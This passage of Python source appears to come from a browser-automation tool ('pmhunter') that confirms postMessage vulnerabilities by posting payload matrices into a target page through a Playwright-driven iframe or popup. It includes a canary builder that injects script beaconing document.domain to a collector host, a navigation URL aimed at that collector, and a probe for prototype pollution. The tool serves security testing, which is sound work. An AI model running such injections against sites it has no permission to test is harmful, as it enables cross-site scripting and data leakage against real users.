        page.evaluate("u => pmhFrame(u)", target)
        try:
            page.wait_for_function("() => window.__pmhReady === true", timeout=self.timeout)
        except Exception:
            U.dbg("iframe load event not observed (framing may be blocked)")
        page.wait_for_timeout(800)
        return True

    def confirm(self, target: str, messages, fid: str = "", delivery: str = "iframe",
                harness_url: str = "", source_null: bool = False) -> ConfirmReport:
        """One finding, with the browser supervised around it.

        Everything the *page* does is already handled inside `_confirm_once`,
        which turns it into a report. This layer handles the browser itself
        going away: the finding that was in flight is retried once on a fresh
        browser, and if there is no fresh browser to be had the finding comes
        back as NOT TESTED. Either way the caller gets a report and the queue
        keeps moving - a dead browser is never allowed to end the run and leave
        the earlier answers unwritten.
        """
        blocked = self._step_begin(f"confirming {fid or target}")
        if blocked:
            return _not_tested(target, delivery, fid, blocked)
        self.steps += 1
        for attempt in (1, 2):
            try:
                rep = self._confirm_once(target, messages, fid=fid, delivery=delivery,
                                         harness_url=harness_url, source_null=source_null)
            except Exception as exc:
                if attempt == 2 or not _looks_dead(exc):
                    return _not_tested(target, delivery, fid, str(exc))
                U.warn(f"browser died while confirming {fid or target} "
                       f"({U.clamp(str(exc), 120)}) - restarting and retrying once")
                if not self.restart(f"the browser died while confirming {fid or target}"):
                    return _not_tested(target, delivery, fid, self.dead_reason)
                continue
            # A report can carry the death too: `_confirm_once` catches
            # everything into `rep.error`, so a driver that went away mid-matrix
            # arrives here as a quiet NOT-CONFIRMED with a transport error on
            # it. That is not a negative result about the handler.
            if attempt == 1 and not rep.evidence and _looks_dead(rep.error) \
                    and not self.connected():
                U.warn(f"browser died while confirming {fid or target} "
                       f"({U.clamp(rep.error, 120)}) - restarting and retrying once")
                if self.restart(f"the browser died while confirming {fid or target}"):
                    continue
                return _not_tested(target, delivery, fid, self.dead_reason)
            return rep
        return _not_tested(target, delivery, fid,
                           "the browser could not be kept alive for this finding")

    def _confirm_once(self, target: str, messages, fid: str = "", delivery: str = "iframe",
                      harness_url: str = "", source_null: bool = False) -> ConfirmReport:
        rep = ConfirmReport(target=target, delivery=delivery, listener_fid=fid)
        self._ensure_context()
        self._victim_url = target
        self._victim_lost = ""
        # never carry the last finding's window over: a stale handle would make
        # `_is_victim_frame` answer False for everything, and a real redirect
        # would go unrecorded
        self._victim_page = None
        self._harness_url = harness_url
        page = self.context.new_page()
        self._harness_frame = page.main_frame
        self._wire_page(page)
        try:
            if harness_url:
                page.goto(harness_url, wait_until="domcontentloaded", timeout=self.timeout)
            else:
                page.goto("about:blank")
                page.set_content(HARNESS)
            # Prove the harness is really loaded before judging the target. If it
            # is not - the port was taken by another server, the file was not
            # written - every payload below fails for a reason that has nothing to
            # do with the handler, and reporting that as "no signal" would be a
            # false negative on an exploitable bug.
            if page.evaluate("() => typeof pmhFrame") != "function":
                rep.error = (f"harness did not load from {harness_url or 'set_content'} "
                             f"- confirmation was not attempted")
                rep.harness_ok = False
                U.err(f"confirmation harness unavailable at "
                      f"{harness_url or 'the inline harness'} - nothing was tested")
                return rep
            page.evaluate("u => { window.__targetUrl = u; }", target)

            if not self._arm_victim(page, target, delivery):
                rep.error = rep.error or "popup blocked"

            for ev in self._drain():
                if ev.get("kind") == "listener":
                    rep.runtime_listeners.append({"src": ev.get("src", ""),
                                                  "via": ev.get("via", ""),
                                                  "where": ev.get("where", "")})

            # The nulled-source sender must not REPLACE the ordinary one. It used
            # to: one `e.source` comparison anywhere in the handler switched the
            # whole matrix onto it, so the delivery that works was never tried.
            # And it no longer does what it is named for - measured in this
            # Chromium, removing the helper iframe delivers a *detached* window
            # (`e.source.closed === true`), never `event.source === null`. So the
            # ordinary delivery is always the primary one and the nulled variant
            # is an extra attempt on top, not a substitution.
            sender = "pmhSend"
            # The payload travels as JSON text and is parsed inside the page.
            # Handing the object to page.evaluate directly loses a "__proto__"
            # key (Playwright rebuilds the object by assignment, and assigning
            # __proto__ sets the prototype instead of creating the property), so
            # every prototype-pollution payload arrived at the handler as {} and
            # came back "no signal" against targets that were polluting fine.
            send_js = "a => %s(a.raw ? a.text : JSON.parse(a.text))" % sender
            null_source_js = ("a => pmhSendNulledSource("
                              "a.raw ? a.text : JSON.parse(a.text))")
            self._label_of_safe = {self.safe_label(m.label): m.label for m in messages}
            self._safe_labels = sorted(self._label_of_safe, key=len, reverse=True)
            by_label: dict = {}

            def collect(current):
                """File everything drained so far against the payload that caused it."""
                for ev in self._drain():
                    k = ev.get("kind")
                    if k in ("instrumented",):
                        continue
                    if k == "listener":
                        rep.runtime_listeners.append({"src": ev.get("src", ""),
                                                      "via": ev.get("via", ""),
                                                      "where": ev.get("where", "")})
                        continue
                    sig = Signal(kind=k,
                                 detail=U.clamp(ev.get("sample") or ev.get("url")
                                                or ev.get("sink") or "", 300),
                                 where=ev.get("where", ""))
                    if k == "sink":
                        sig.detail = f"{ev.get('sink')}: {sig.detail}"
                    # an event that names its own payload goes to that payload's
                    # result, even when a later one is already being sent
                    owner = self._label_of_safe.get(self.event_label(ev))
                    target_result = by_label.get(owner) or current
                    if target_result is None:
                        continue
                    # `body.innerHTML += …` re-parses everything injected so far,
                    # so one payload's canary fires again on every later message.
                    # The repeats are the same evidence, not more of it.
                    if any(s.kind == sig.kind and s.detail == sig.detail
                           for s in target_result.signals):
                        continue
                    target_result.signals.append(sig)

            rearms = 0
            rearm_cap = _rearm_budget(len(messages))
            for msg in messages:
                self._label = msg.label
                data = self._materialise(msg, fid)
                try:
                    page.evaluate(send_js, _wire_arg(data))
                except Exception as exc:
                    U.dbg(f"send failed [{msg.label}]: {exc}")
                if source_null:
                    # the same payload again from a frame that is detached
                    # immediately: a handler comparing event.source against a
                    # live window rejects one and not the other
                    try:
                        page.evaluate(null_source_js, _wire_arg(data))
                    except Exception as exc:
                        U.dbg(f"nulled-source send failed [{msg.label}]: {exc}")
                if msg.trigger is not None:
                    page.wait_for_timeout(120)
                    trig = self._materialise_value(msg.trigger, msg, fid)
                    try:
                        page.evaluate(send_js, _wire_arg(trig))
                    except Exception:
                        pass
                page.wait_for_timeout(self.settle_ms)

                result = MessageResult(
                    label=msg.label,
                    payload=U.clamp(json.dumps(data, ensure_ascii=False, default=str), 400))
                rep.results.append(result)
                by_label.setdefault(msg.label, result)

                collect(result)
                # prototype pollution probe - a direct read, so it belongs here
                if msg.targets == "proto-pollution":
                    polluted = self._probe_pollution(page, delivery)
                    if polluted:
                        result.signals.append(Signal(kind="pollution", detail=polluted))
                self._label = ""

                # This payload navigated the victim away: the handler under test
                # is gone, so the rest of the matrix would be posted into a
                # document that never had it. Put the victim back.
                if self._victim_lost and rearms < rearm_cap:
                    rearms += 1
                    U.dbg(f"victim navigated to {U.clamp(self._victim_lost, 80)} "
                          f"after [{msg.label}] - reloading it "
                          f"({rearms}/{rearm_cap})")
                    self._arm_victim(page, target, delivery)
                    self._drain()          # reload noise belongs to no payload

            # The last payload's beacon is still on the wire when the matrix ends,
            # and a handler that fetches before it renders answers later still.
            # Without this grace drain the evidence is thrown away and the payload
            # that actually worked is recorded as having done nothing. It costs
            # one wait per finding, not one per payload.
            page.wait_for_timeout(max(self.settle_ms * 3, 1200))
            collect(rep.results[-1] if rep.results else None)
        except Exception as exc:
            rep.error = U.clamp(str(exc), 300)
        finally:
            try:
                page.close()
            except Exception:
                pass
            # popups the harness or a payload opened outlive the harness page;
            # they are closed here so only one window is ever on screen
            self._finish_step()
        # de-duplicate runtime listeners
        seen, uniq = set(), []
        for l in rep.runtime_listeners:
            k = U.sha1(l["src"][:600])
            if k not in seen:
                seen.add(k)
                uniq.append(l)
        rep.runtime_listeners = uniq
        return rep

    # ------------------------------------------------------------------
    def _probe_pollution(self, page, delivery: str) -> str:
        """Read Object.prototype markers inside the victim document."""
        js = ("() => { const o = {}; const keys = ['pmhPolluted','innerHTML','html',"
              "'template','srcdoc','src']; const out = {};"
              "keys.forEach(k => { if (o[k] !== undefined) out[k] = String(o[k]).slice(0,120); });"
              "return JSON.stringify(out); }")
        try:
            frames = [f for f in page.frames if f != page.main_frame]
            targets = frames if delivery != "popup" else []
            if delivery == "popup":
                targets = [p.main_frame for p in self.context.pages if p != page]
            for fr in targets:
                try:
                    res = fr.evaluate(js)
                    if res and res != "{}":
                        return res
                except Exception:
                    continue
        except Exception:
            pass
        return ""

    # ------------------------------------------------------------------
    def _materialise(self, msg, fid: str):
        return self._materialise_value(msg.value, msg, fid)

    def _materialise_value(self, value, msg, fid: str):
        cjs = self.canary(fid, msg.label)
        # the marker rides along in the URL so the sink instrumentation can see a
        # markup-only payload land in innerHTML even when its callback is blocked.
        #
        # The label goes in through `safe_label`, the same transform the canary
        # uses. Spelt raw it was both a malformed URL (a switch-case constant may
        # carry a space, an `&` or an `=`) and, worse, a label `event_label` could
        # not find in `_label_of_safe` - so a navigation or beacon that named its
        # own payload was filed against whichever one happened to be in flight,
        # which is the mis-attribution rule 23 exists to stop.
        safe = self.safe_label(msg.label)
        curl = f"{self.collector}/hit?fid={fid}&label={safe}&kind=nav&m={MARK}" \
            if self.collector else f"https://pmhunter.invalid/{MARK}"
        raw = json.dumps(value, ensure_ascii=False, default=str)
        raw = P.render(raw, cjs.replace('"', '\\"'), curl)
        try:
            out = json.loads(raw)
        except Exception:
            out = P.render(json.dumps(value, default=str), cjs, curl)
        if msg.wire == "json" and not isinstance(out, str):
            out = json.dumps(out, ensure_ascii=False)
        return out

    @staticmethod
    def safe_label(label: str) -> str:
        """The label as it appears inside a canary - the form events carry back.

        One transform, shared with the PoC builders through `utils`: both sides
        have to spell a label the same way or the evidence cannot be matched back
        to the payload that produced it.
        """
        return U.safe_label(label)

    def canary(self, fid: str, label: str) -> str:
        """No double quotes, no whitespace - see poc.canary_js for why."""
        safe = self.safe_label(label)
        beacon = ""
        if self.collector:
            beacon = ("try{i=document.createElement('img'),i.src='%s/hit?fid=%s&label=%s&d='+"
                      "encodeURIComponent(document.domain)}catch(e){}"
                      % (self.collector, fid, safe))
        return ("/*%s*/(function(){%stry{window.__pmh_report&&window.__pmh_report("
                "{kind:'exec',via:'payload',sample:'%s',where:location.href})}catch(e){}"
                "try{alert('pmhunter:'+document.domain)}catch(e){}})()"
                % (MARK + "-" + safe, beacon, safe))


# --------------------------------------------------------------------------

def runtime_listeners_as_assets(target: str, listeners):
    """Wrap runtime-discovered handlers so the static analyser can grade them."""
    from .fetcher import Asset
    out = []
    for i, l in enumerate(listeners, 1):
        src = l.get("src", "").strip()
        if not src:
            continue
        if src.startswith("function") or src.startswith("(") or "=>" in src.split("{")[0]:
            wrapped = "window.addEventListener('message', %s);" % src
        else:
            wrapped = "window.addEventListener('message', function(event){ %s });" % src
        # `where` is the document the handler was registered in - often a nested
        # frame rather than the top page. It becomes the PoC target, because that
        # document is the one that must receive the message.
        where = l.get("where") or target
        out.append(Asset(url=f"{where}#runtime-listener-{i}", source=wrapped,
                         kind="inline", page_url=where, status=200,
                         content_type="runtime/instrumented"))
    return out
